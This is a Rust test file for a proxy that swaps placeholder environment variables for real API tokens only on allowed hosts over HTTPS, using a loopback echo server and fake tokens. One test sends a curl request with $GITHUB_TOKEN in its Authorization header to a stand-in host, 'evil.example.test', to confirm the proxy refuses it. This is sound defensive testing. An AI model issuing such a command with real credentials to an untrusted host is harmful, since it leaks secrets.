use super::*;
use bytes::Bytes;
use http_body_util::{BodyExt, Full};
use hyper::{Request, Response, body::Incoming, service::service_fn};
use hyper_util::rt::TokioIo;
use rcgen::{BasicConstraints, CertificateParams, CertifiedIssuer, IsCa, KeyPair};
use rustls::pki_types::CertificateDer;
use rustls::pki_types::{PrivateKeyDer, PrivatePkcs8KeyDer};
use secrecy::SecretString;
use std::{convert::Infallible, process::Stdio};
use std::{
    net::SocketAddr,
    sync::{Arc, Mutex},
};
use tokio::net::TcpListener;
use tokio::process::Command;
use tokio_rustls::TlsAcceptor;

/// A fake token; never a real one.
const VALUE: &str = "fake-token-0123456789";
const OTHER_VALUE: &str = "other-fake-value-987";

/// What the test server received of each request: its authorization
/// header, its path and query and its body.
pub(crate) type Seen = Arc<Mutex<Vec<String>>>;

/// An HTTPS server on loopback answering as every name in `names`, with a
/// certificate from its own CA. It echoes what it received.
pub(crate) async fn echo_server(names: &[&str]) -> (SocketAddr, CertificateDer<'static>, Seen) {
    let mut ca_params = CertificateParams::default();
    ca_params.is_ca = IsCa::Ca(BasicConstraints::Unconstrained);
    let ca = CertifiedIssuer::self_signed(ca_params, KeyPair::generate().unwrap()).unwrap();
    let key = KeyPair::generate().unwrap();
    let names: Vec<String> = names.iter().map(|name| (*name).to_owned()).collect();
    let cert = CertificateParams::new(names)
        .unwrap()
        .signed_by(&key, &ca)
        .unwrap();
    let key = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key.serialize_der()));
    let config = rustls::ServerConfig::builder_with_provider(provider())
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(vec![cert.der().clone()], key)
        .unwrap();
    let acceptor = TlsAcceptor::from(Arc::new(config));
    let listener = TcpListener::bind(("127.0.0.1", 0)).await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen: Seen = Arc::default();
    let kept = seen.clone();

    tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = listener.accept().await else {
                return;
            };
            let acceptor = acceptor.clone();
            let seen = kept.clone();

            tokio::spawn(async move {
                let Ok(tls) = acceptor.accept(stream).await else {
                    return;
                };
                let service = service_fn(move |request: Request<Incoming>| {
                    let seen = seen.clone();
                    async move {
                        let auth = request
                            .headers()
                            .get("authorization")
                            .map(|v| v.to_str().unwrap_or_default().to_owned())
                            .unwrap_or_default();
                        let uri = request.uri().to_string();
                        let body = request.into_body().collect().await.unwrap().to_bytes();
                        let body = String::from_utf8_lossy(&body).into_owned();
                        let echo = format!("auth={auth}\nuri={uri}\nbody={body}");
                        seen.lock().unwrap().push(echo.clone());
                        Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(echo))))
                    }
                });
                let _ = hyper::server::conn::http1::Builder::new()
                    .serve_connection(TokioIo::new(tls), service)
                    .await;
            });
        }
    });

    (addr, ca.der().clone(), seen)
}

struct Fixture {
    proxy: Proxy,
    addr: SocketAddr,
    seen: Seen,
    _dir: tempfile::TempDir,
}

/// The proxy, trusting the echo server, which answers as the hosts the tests use.
async fn fixture() -> Fixture {
    let hosts = ["api.example.test", "evil.example.test"];
    let (addr, ca, seen) = echo_server(&hosts).await;
    let dir = tempfile::tempdir().unwrap();
    let proxy = Proxy::start(ProxyConfig {
        dir: dir.path().to_owned(),
        system_bundle: None,
        extra_roots: vec![ca],
        pins: hosts
            .iter()
            .map(|host| ((*host).to_owned(), addr))
            .collect(),
    })
    .await
    .unwrap();

    Fixture {
        proxy,
        addr,
        seen,
        _dir: dir,
    }
}

fn grant(name: &str, value: &str, hosts: &[&str]) -> Grant {
    Grant {
        name: name.parse().unwrap(),
        value: SecretString::from(value),
        hosts: hosts.iter().map(|host| host.parse().unwrap()).collect(),
    }
}

/// Runs `script` with bash and the lease's environment, returning its stdout.
async fn run(lease: &Lease, script: &str) -> String {
    let output = Command::new("bash")
        .args(["-c", script])
        .env_clear()
        .env("PATH", "/usr/local/bin:/usr/bin:/bin")
        .envs(lease.env().iter().map(|(k, v)| (k.as_str(), v.as_str())))
        .stdin(Stdio::null())
        .output()
        .await
        .unwrap();
    let mut text = String::from_utf8_lossy(&output.stdout).into_owned();
    text.push_str(&String::from_utf8_lossy(&output.stderr));
    text
}

fn port(fixture: &Fixture) -> u16 {
    fixture.addr.port()
}

#[tokio::test]
async fn curl_through_the_proxy_sends_the_real_value_to_an_allowed_host() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["*.example.test"])]);
    let port = port(&fixture);

    let out = run(
        &lease,
        &format!(
            "curl -sS -H \"Authorization: Bearer $GITHUB_TOKEN\" \
             \"https://api.example.test:{port}/x?token=$GITHUB_TOKEN\" -d \"t=$GITHUB_TOKEN\""
        ),
    )
    .await;

    let seen = fixture.seen.lock().unwrap().clone();
    assert_eq!(seen.len(), 1, "the server got one request: {out}");
    assert!(
        seen[0].contains(&format!("auth=Bearer {VALUE}")),
        "{}",
        seen[0]
    );
    assert!(seen[0].contains(&format!("token={VALUE}")), "{}", seen[0]);
    assert!(seen[0].contains(&format!("body=t={VALUE}")), "{}", seen[0]);
    // The echoed value comes back as the placeholder.
    assert!(!out.contains(VALUE), "the command saw the value: {out}");
    assert!(
        out.contains("auth=Bearer thingy-secret-GITHUB_TOKEN-"),
        "{out}"
    );
}

#[tokio::test]
async fn python_trusts_the_proxys_certificates() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["api.example.test"])]);
    let port = port(&fixture);

    // Python 3.13 and later check certificates strictly.
    let out = run(
        &lease,
        &format!(
            "python3 -c \"import os, urllib.request; \
             r = urllib.request.Request('https://api.example.test:{port}/', \
             headers={{'Authorization': 'Bearer ' + os.environ['GITHUB_TOKEN']}}); \
             print(urllib.request.urlopen(r).status)\""
        ),
    )
    .await;

    assert_eq!(out.trim(), "200", "{out}");
    let seen = fixture.seen.lock().unwrap().clone();
    assert!(
        seen[0].contains(&format!("auth=Bearer {VALUE}")),
        "{seen:?}"
    );
}

#[tokio::test]
async fn a_basic_login_carries_the_value() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["api.example.test"])]);
    let port = port(&fixture);

    run(
        &lease,
        &format!("curl -sS -u \"x:$GITHUB_TOKEN\" https://api.example.test:{port}/"),
    )
    .await;

    let expected = base64::Engine::encode(
        &base64::engine::general_purpose::STANDARD,
        format!("x:{VALUE}"),
    );
    let seen = fixture.seen.lock().unwrap().clone();
    assert!(
        seen[0].contains(&format!("auth=Basic {expected}")),
        "{}",
        seen[0]
    );
}

#[tokio::test]
async fn a_placeholder_is_refused_for_a_host_its_secret_is_not_allowed_for() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["api.example.test"])]);
    let port = port(&fixture);

    let out = run(
        &lease,
        &format!(
            "curl -sS -w ' %{{http_code}}' -H \"Authorization: Bearer $GITHUB_TOKEN\" \
             https://evil.example.test:{port}/"
        ),
    )
    .await;

    assert!(
        fixture.seen.lock().unwrap().is_empty(),
        "it reached the server"
    );
    assert!(
        out.contains("GITHUB_TOKEN is not allowed for evil.example.test"),
        "{out}"
    );
    assert!(out.ends_with(" 403"), "{out}");
}

#[tokio::test]
async fn one_secret_does_not_open_another_secrets_host() {
    let fixture = fixture().await;
    let lease = fixture.proxy.lease(vec![
        grant("GITHUB_TOKEN", VALUE, &["api.example.test"]),
        grant("OTHER_KEY", OTHER_VALUE, &["evil.example.test"]),
    ]);
    let port = port(&fixture);

    let out = run(
        &lease,
        &format!("curl -sS -H \"X-Key: $OTHER_KEY\" https://api.example.test:{port}/"),
    )
    .await;

    assert!(fixture.seen.lock().unwrap().is_empty());
    assert!(
        out.contains("OTHER_KEY is not allowed for api.example.test"),
        "{out}"
    );
}

#[tokio::test]
async fn a_placeholder_never_goes_over_plain_http() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["api.example.test"])]);
    let port = port(&fixture);

    let out = run(
        &lease,
        &format!("curl -sS \"http://api.example.test:{port}/?t=$GITHUB_TOKEN\""),
    )
    .await;

    assert!(out.contains("GITHUB_TOKEN only goes over HTTPS"), "{out}");
}

#[tokio::test]
async fn a_dropped_lease_swaps_nothing() {
    let fixture = fixture().await;
    let lease = fixture
        .proxy
        .lease(vec![grant("GITHUB_TOKEN", VALUE, &["api.example.test"])]);
    let placeholder = lease.env()[0].1.clone();
    let env = lease.env().to_vec();
    drop(lease);
    let port = port(&fixture);

    let output = Command::new("curl")
        .args([
            "-sS",
            "-H",
            &format!("Authorization: Bearer {placeholder}"),
            &format!("https://api.example.test:{port}/"),
        ])
        .env_clear()
        .envs(env)
        .output()
        .await
        .unwrap();

    // With nothing live the tunnel is not read, so the proxy's CA never answers.
    let seen = fixture.seen.lock().unwrap().clone();
    assert!(seen.iter().all(|seen| !seen.contains(VALUE)), "{seen:?}");
    assert!(!String::from_utf8_lossy(&output.stdout).contains(VALUE));
}

#[test]
fn swapping_finds_every_occurrence() {
    assert_eq!(
        swap::replace(b"a-PH-b-PH", b"PH", b"value").as_deref(),
        Some(&b"a-value-b-value"[..])
    );
    assert_eq!(swap::replace(b"nothing", b"PH", b"value"), None);
}
